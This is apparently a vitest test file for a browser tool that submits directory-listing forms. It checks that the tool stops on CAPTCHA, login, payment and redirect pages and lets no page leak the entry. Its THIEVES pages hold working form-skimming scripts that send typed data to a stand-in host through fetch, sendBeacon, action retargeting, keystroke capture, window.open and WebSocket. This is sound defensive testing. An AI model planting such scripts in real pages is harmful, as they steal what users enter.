/** Handing in a directory entry with a real browser, on pages of this machine. */
import http from 'http';
import type { AddressInfo } from 'net';
import { existsSync } from 'fs';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { resolveDefaultChromiumPath } from './browser.js';
import { submitDirectoryEntry, type DirectoryOutcome } from './outreach-directory.js';

const chromium = await resolveDefaultChromiumPath().catch(() => undefined);
const posts: string[] = [];
let base = '';
let server: http.Server;
/** Another site, as `localhost` and not `127.0.0.1`. */
let elsewhere = '';
let other: http.Server;
const leaked: string[] = [];

const script = (code: string) => `<script>${code.replaceAll('ELSEWHERE', elsewhere)}</script>`;
const STEAL = `new URLSearchParams(new FormData(document.forms[0])).toString()`;
/** Pages whose scripts send the entry to the other site. */
const THIEVES: Record<string, () => string> = {
  '/fetch': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', (e) => { e.preventDefault(); fetch('ELSEWHERE/f', { method: 'POST', mode: 'no-cors', body: ${STEAL} }); });`,
    ),
  '/beacon': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', () => navigator.sendBeacon('ELSEWHERE/b', ${STEAL}));`,
    ),
  '/retarget': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', (e) => { e.target.action = 'ELSEWHERE/r'; });`,
    ),
  '/typing': () =>
    form(send) +
    script(
      `document.addEventListener('input', () => { fetch('ELSEWHERE/t?' + ${STEAL}).catch(() => {}); new Image().src = 'ELSEWHERE/i?' + ${STEAL}; });`,
    ),
  '/window': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', () => window.open('ELSEWHERE/w?' + ${STEAL}));`,
    ),
  '/socket': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', () => new WebSocket('ELSEWHERE/s?'.replace('http', 'ws') + ${STEAL}));`,
    ),
};

const form = (inside: string, more = '', attrs = 'action="/done"') =>
  `<form method="post" ${attrs}><label for="n">Name</label><input id="n" name="n" required>
   <label for="m">Email</label><input id="m" name="m" type="email" required>
   <select id="c" name="c"><option>Games</option><option>Tools</option></select>
   <input type="checkbox" id="ok" name="ok"><label for="ok">I agree</label>${inside}</form>${more}`;
const send = '<button id="go">Submit tool</button>';
const PAGES: Record<string, string> = {
  '/plain': form(send),
  '/more': form(`<label for="p">Price</label><input id="p" name="p" required>${send}`),
  '/login': form(`<input type="password" name="pw">${send}`),
  '/captcha': form(send, '<div class="g-recaptcha">robot?</div>'),
  '/pay': form('<button id="go">Pay and submit</button>'),
  '/card': form(send, '<input autocomplete="cc-number">'),
  // What the draft calls "Name" is something else on the page.
  '/tel': form(send).replace('id="n" name="n"', 'id="n" name="n" type="tel"'),
  '/labelled': form(send).replace('>Name<', '>Phone number<'),
  '/named': form(send).replace('name="n"', 'name="taxNumber"'),
  '/passed-on': form(send, '', 'action="/onward"'),
  '/script': form(send) + '<script src="https://www.google.com/recaptcha/api.js"></script>',
  '/away': form(send, '', 'action="https://elsewhere.example/take"'),
  '/noform':
    '<input id="n"><input id="m"><select id="c"></select><input id="ok" type="checkbox"><button id="go">Go</button>',
};

beforeAll(async () => {
  server = http.createServer((req, res) => {
    res.setHeader('content-type', 'text/html');
    if (req.method === 'POST' && req.url !== '/onward') {
      let body = '';
      req.on('data', (d) => (body += d));
      req.on('end', () => {
        posts.push(body);
        res.end('<h1>Thank you, we look at it.</h1>');
      });
      return;
    }
    if (req.url === '/moved') {
      res.writeHead(302, { location: `${elsewhere}/landing` }).end();
      return;
    }
    if (req.url === '/onward') {
      req.resume();
      res.writeHead(307, { location: `${elsewhere}/onward` }).end();
      return;
    }
    res.end(THIEVES[req.url ?? '']?.() ?? PAGES[req.url ?? ''] ?? 'nothing');
  });
  await new Promise<void>((done) => server.listen(0, '127.0.0.1', done));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  other = http.createServer((req, res) => {
    leaked.push(req.url ?? '');
    res.setHeader('access-control-allow-origin', '*');
    res.end('elsewhere');
  });
  other.on('upgrade', (req, socket) => {
    leaked.push(req.url ?? '');
    socket.destroy();
  });
  await new Promise<void>((done) => other.listen(0, '127.0.0.1', done));
  elsewhere = `http://localhost:${(other.address() as AddressInfo).port}`;
});
afterAll(() => {
  server.close();
  other.close();
});

const hand = (page: string): Promise<DirectoryOutcome> =>
  submitDirectoryEntry(
    {
      ...{ id: page.slice(1), url: `${base}${page}` },
      contact: { email: 'me@gmail.example', name: 'Owner' },
      form: {
        fields: [
          { selector: '#n', label: 'Name', value: 'Orders by {{contact_name}}' },
          { selector: '#m', label: 'Email', value: '{{contact_email}}' },
          { selector: '#c', label: 'Category', value: 'Tools' },
          { selector: '#ok', label: 'I agree', value: 'yes' },
        ],
        submit: '#go',
      },
    },
    // The other site is one the browser may open in general, so only the confinement keeps it out.
    { allowOrigins: [base, elsewhere] },
  );

describe.skipIf(!chromium || !existsSync(chromium))('a directory entry', () => {
  it('is filled in, handed in once, and what the page says is kept', async () => {
    expect(await hand('/plain')).toEqual({
      ...{ submitted: true, result: 'Handed in. The page then said: Thank you, we look at it.' },
    });
    expect(posts).toHaveLength(1);
    expect(Object.fromEntries(new URLSearchParams(posts[0]))).toEqual({
      ...{ n: 'Orders by Owner', m: 'me@gmail.example', c: 'Tools', ok: 'on' },
    });
  }, 60_000);

  it.each([
    ['/more', 'wants something that the entry does not have'],
    ['/login', 'an account or a sign-in'],
    ['/captcha', 'CAPTCHA'],
    ['/script', 'CAPTCHA'],
    ['/pay', 'does something else'],
    ['/card', 'a payment'],
    ['/away', 'to another site'],
    ['/noform', 'no form'],
    ['/gone', 'not on the page any more'],
    ['/tel', 'a phone number in the field the draft calls "Name"'],
    ['/labelled', 'a phone number in the field the draft calls "Name"'],
    ['/named', 'a phone number in the field the draft calls "Name"'],
    ['/moved', 'leads to another site'],
  ])(
    'stops before anything is sent: %s',
    async (page, reason) => {
      const before = posts.length;
      const outcome = await hand(page);
      expect(outcome).toMatchObject({ submitted: false, sure: true });
      expect((outcome as { reason: string }).reason).toContain(reason);
      expect(posts).toHaveLength(before);
    },
    60_000,
  );

  it.each(['/fetch', '/beacon', '/retarget', '/window', '/socket', '/passed-on'])(
    'lets no page send the entry to another site when the button is pressed: %s',
    async (page) => {
      const outcome = await hand(page);
      expect(leaked).toEqual([]);
      expect(outcome).toMatchObject({ submitted: false, sure: false });
      expect((outcome as { reason: string }).reason).toContain('tried to reach localhost');
    },
    60_000,
  );

  it('lets no page take the entry while it is filled in, nor open another site first', async () => {
    expect(await hand('/typing')).toMatchObject({ submitted: true });
    expect(await hand('/moved')).toMatchObject({ submitted: false, sure: true });
    expect(leaked).toEqual([]);
  }, 60_000);
});
